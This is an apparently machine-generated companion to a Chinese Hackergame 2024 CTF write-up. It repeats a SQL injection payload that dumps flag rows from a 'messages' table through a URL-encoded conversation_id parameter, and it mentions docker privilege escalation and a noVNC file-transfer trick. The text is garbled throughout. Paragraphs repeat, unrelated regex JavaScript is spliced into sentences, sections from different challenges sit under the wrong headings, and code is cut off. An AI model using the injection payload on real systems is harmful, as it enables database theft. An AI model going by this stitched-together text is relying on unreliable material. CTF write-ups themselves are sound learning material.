# Sparkcyf Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5E18167FDC830F6A`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/sparkcyf/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/sparkcyf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

观察代码注意到了可能可以进行SQL注入： def generate_search_payload(): 构造搜索所有包含flag记录的payload 使用group_concat将多条记录合并,用换行符分隔 payload = "' UNION SELECT 'Flags', group_concat(id || ' | ' || title || ' | ' || contents, char(10)) " payload += "FROM messages WHERE contents LIKE '%flag%' OR title LIKE '%flag%' -- " URL编码 encoded_payload = urllib.parse.quote(payload) 构造完整URL url = f"/view?conversation_id={encoded_payload}" return url var states = nfa(b, base) for (var i = 0; i < states.length; i++) states = reduce(states, i); return states[0][0] != 'phi' && new RegExp('^' + wrap(states[0][0]) + '$'); } function test(reg, base) { if (!base) base = 10; var x = []; for (var i = 0; i < 100; i++) x.push(i); return x.map(fun

## Concept

观察代码注意到了可能可以进行SQL注入： def generate_search_payload(): 构造搜索所有包含flag记录的payload 使用group_concat将多条记录合并,用换行符分隔 payload = "' UNION SELECT 'Flags', group_concat(id || ' | ' || title || ' | ' || contents, char(10)) " payload += "FROM messages WHERE contents LIKE '%flag%' OR title LIKE '%flag%' -- " URL编码 encoded_payload = urllib.parse.quote(payload) 构造完整URL url = f"/view?conversation_id={encoded_payload}" return url var states = nfa(b, base) for (var i = 0; i < states.length; i++) states = reduce(states, i); return states[0][0] != 'phi' && new RegExp('^' + wrap(states[0][0]) + '$'); } function test(reg, base) { if (!base) base = 10; var x = []; for (var i = 0; i < 100; i++) x.push(i); return x.map(fun

## Objective

Reproduce the documented solution for Sparkcyf Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PaoluGPT
- PaoluGPT (command 2)
- PaoluGPT (command 3)

## Tools

python, strings, file, docker

## Phases

### analysis: PaoluGPT

观察代码注意到了可能可以进行SQL注入： def generate_search_payload(): 构造搜索所有包含flag记录的payload 使用group_concat将多条记录合并,用换行符分隔 payload = "' UNION SELECT 'Flags', group_concat(id || ' | ' || title || ' | ' || contents, char(10)) " payload += "FROM messages WHERE contents LIKE '%flag%' OR title LIKE '%flag%' -- " URL编码 encoded_payload = urllib.parse.quote(payload) 构造完整URL url = f"/view?conversation_id={encoded_payload}" return url var states = nfa(b, base) for (var i = 0; i < states.length; i++) states = reduce(states,

Documented artifact:
在浏览器里粘贴进去得到的网页里搜索flag就能找到两个小题的flag了。

## 强大的正则表达式

### mod16

参考wikipedia的整除规则，做了一个匹配（只匹配了1，2，4，考虑到随机到四位数以下的概率很小）：

| 千位数是偶数时，末三位能被16整除。        | 25万4176：千位数4是偶数，末三位176，能被16整除。          |
| ----------------------------------------- | --------------------------------------------------------- |
| 千位数是奇数时，末三位加8能被16整除。     | 3408：千位数3是奇数，末三位408＋8＝416，能被16整除。      |
| 末两位与其余位乘4相加，其结果能被16整除。 | 176：1×4＋76＝80，1168：11×4＋68＝112，两者都能被16整除。 |
| 末四位能被16整除。                        | 15万7648：末四位7648能被16整除。                          |

最后会得到一个很长的regex（因为穷举了10000以内可以被16整除的数）

**Expected:** 得到了一个如下的query：
...
### mod13

在Stack Exchange上找到了这个[答案](https://codegolf.stackexchange.com/questions/3503/hard-code-golf-regex-for-divisibility-by-7/3580#3580)，并且微调了一下，把生成的正则里的`(0+)?`换成了`0*`以满足题目的要求。
...
这时这个base64后的文件大概有209k（大概20多万个字符），如果拿键盘宏输入的话每秒的输入速度大概要到300多个字符，这是正常的键盘宏做不到的。

随后笔者注意到我可以直接往`noVNC_keyboardinput`里写入数据再发送，在保证novnc不卡死的情况下，大概每次能发送1万个字符（两次发送之间最好隔10秒左右，让缓冲区里的输入能够完全执行），因此在llm的辅助下写了以下的传输js（粘贴进浏览器的console即可使用）
...

把网页传输进去之后，解码base64，解压出网页之后用python开个http服务器host网页即可：
...
在网上找到了[这篇文章](https://www.mendelowski.com/til/2024/07/no-new-privileges-docker)，作者提到了可以让docker里的用户用su提权到root，就可以干和`docker run --rm`之后一样的事情了。因此，我们制作一个简单的image：

### analysis: PaoluGPT (command 2)

观察代码注意到了可能可以进行SQL注入： def generate_search_payload(): 构造搜索所有包含flag记录的payload 使用group_concat将多条记录合并,用换行符分隔 payload = "' UNION SELECT 'Flags', group_concat(id || ' | ' || title || ' | ' || contents, char(10)) " payload += "FROM messages WHERE contents LIKE '%flag%' OR title LIKE '%flag%' -- " URL编码 encoded_payload = urllib.parse.quote(payload) 构造完整URL url = f"/view?conversation_id={encoded_payload}" return url var states = nfa(b, base) for (var i = 0; i < states.length; i++) states = reduce(states,

**Expected:** 得到了一个如下的query：
...
### mod13

在Stack Exchange上找到了这个[答案](https://codegolf.stackexchange.com/questions/3503/hard-code-golf-regex-for-divisibility-by-7/3580#3580)，并且微调了一下，把生成的正则里的`(0+)?`换成了`0*`以满足题目的要求。
...
这时这个base64后的文件大概有209k（大概20多万个字符），如果拿键盘宏输入的话每秒的输入速度大概要到300多个字符，这是正常的键盘宏做不到的。

随后笔者注意到我可以直接往`noVNC_keyboardinput`里写入数据再发送，在保证novnc不卡死的情况下，大概每次能发送1万个字符（两次发送之间最好隔10秒左右，让缓冲区里的输入能够完全执行），因此在llm的辅助下写了以下的传输js（粘贴进浏览器的console即可使用）
...

把网页传输进去之后，解码base64，解压出网页之后用python开个http服务器host网页即可：
...
在网上找到了[这篇文章](https://www.mendelowski.com/til/2024/07/no-new-privileges-docker)，作者提到了可以让docker里的用户用su提权到root，就可以干和`docker run --rm`之后一样的事情了。因此，我们制作一个简单的image：

### analysis: PaoluGPT (command 3)

观察代码注意到了可能可以进行SQL注入： def generate_search_payload(): 构造搜索所有包含flag记录的payload 使用group_concat将多条记录合并,用换行符分隔 payload = "' UNION SELECT 'Flags', group_concat(id || ' | ' || title || ' | ' || contents, char(10)) " payload += "FROM messages WHERE contents LIKE '%flag%' OR title LIKE '%flag%' -- " URL编码 encoded_payload = urllib.parse.quote(payload) 构造完整URL url = f"/view?conversation_id={encoded_payload}" return url var states = nfa(b, base) for (var i = 0; i < states.length; i++) states = reduce(states,

Documented artifact:
## 无法获得的秘密

vm只能用novnc访问，并且不能拖文件，也不能共享剪贴板，读取信息也只能通过屏幕，写入信息只能通过键盘输入和鼠标。首先我们可以思考一下如何利用vm里已有的软件。经过观察，除了常见的命令行软件，这个机器里有python，也有浏览器（意味着至少能运行python和javascript代码）。

笔者在几周前正好看到过一位开发者开发过一个名为[qrs](https://github.com/qifi-dev/qrs)的「网页传输数据」的包。这个包通过把文件编码进二维码，然后用喷泉码的方式把二维码显示在屏幕上来让屏幕另一边的「客户端」收取信息。笔者随即尝试把qrs的网页编译出来，去掉了图片（减小体积），压缩后base64。

**Expected:** 得到了一个如下的query：
...
### mod13

在Stack Exchange上找到了这个[答案](https://codegolf.stackexchange.com/questions/3503/hard-code-golf-regex-for-divisibility-by-7/3580#3580)，并且微调了一下，把生成的正则里的`(0+)?`换成了`0*`以满足题目的要求。
...
这时这个base64后的文件大概有209k（大概20多万个字符），如果拿键盘宏输入的话每秒的输入速度大概要到300多个字符，这是正常的键盘宏做不到的。

随后笔者注意到我可以直接往`noVNC_keyboardinput`里写入数据再发送，在保证novnc不卡死的情况下，大概每次能发送1万个字符（两次发送之间最好隔10秒左右，让缓冲区里的输入能够完全执行），因此在llm的辅助下写了以下的传输js（粘贴进浏览器的console即可使用）
...

把网页传输进去之后，解码base64，解压出网页之后用python开个http服务器host网页即可：
...
在网上找到了[这篇文章](https://www.mendelowski.com/til/2024/07/no-new-privileges-docker)，作者提到了可以让docker里的用户用su提权到root，就可以干和`docker run --rm`之后一样的事情了。因此，我们制作一个简单的image：

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/sparkcyf/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/sparkcyf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
